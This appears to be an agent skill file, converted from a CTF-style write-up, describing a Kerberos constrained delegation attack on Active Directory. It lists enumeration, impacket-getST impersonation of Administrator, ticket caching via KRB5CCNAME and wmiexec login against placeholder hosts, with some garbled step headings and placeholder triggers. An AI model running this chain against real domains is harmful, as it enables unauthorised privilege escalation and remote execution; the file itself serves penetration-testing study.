---
id: challenge-constrained-delegation-attack-551af6
name: constrained delegation attack
description: Reference: https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation#prerequisites
category: pwn
triggers: [constrained delegation attack, general, unknown, constrained, delegation, attack]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-676e58eb4783
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# constrained delegation attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-676e58eb4783.json` (`TECH-F03B8D157E47D6D7`)
**Source validation:** `imported`

## When to use

- constrained delegation attack
- general
- Unknown

## Steps

### 1. Check if Kerberos Constrained Delegation Enabled for User

Reference: https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation#prerequisites

```bash
Get-NetUser -TrustedToAuth
```

### 2. 1. Request Service Ticket for Another User

The target SPN needs to be allowed for delegation.

```bash
# -k: Use Kerberos Auth
impacket-getST -k -impersonate Administrator -spn cifs/dc.example.local example.local/UserName
```

### 3. 2. Use the Service Ticket

After getting the service ticket, we can use it for further pentesting. We need to add the environment variable as below: Login to Services with Kerberos Auth k: Use Kerberos Auth no-pass: No password impacket-wmiexec example.local/Administrator@example.local -k -no-pass

```bash
export KRB5CCNAME=`pwd`/Administrator.ccache

# Check by listing tickets.
# If the klist command not found, install it by `apt install krb5-user`
klist
```

## Placeholders to review

`KRB5CCNAME`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
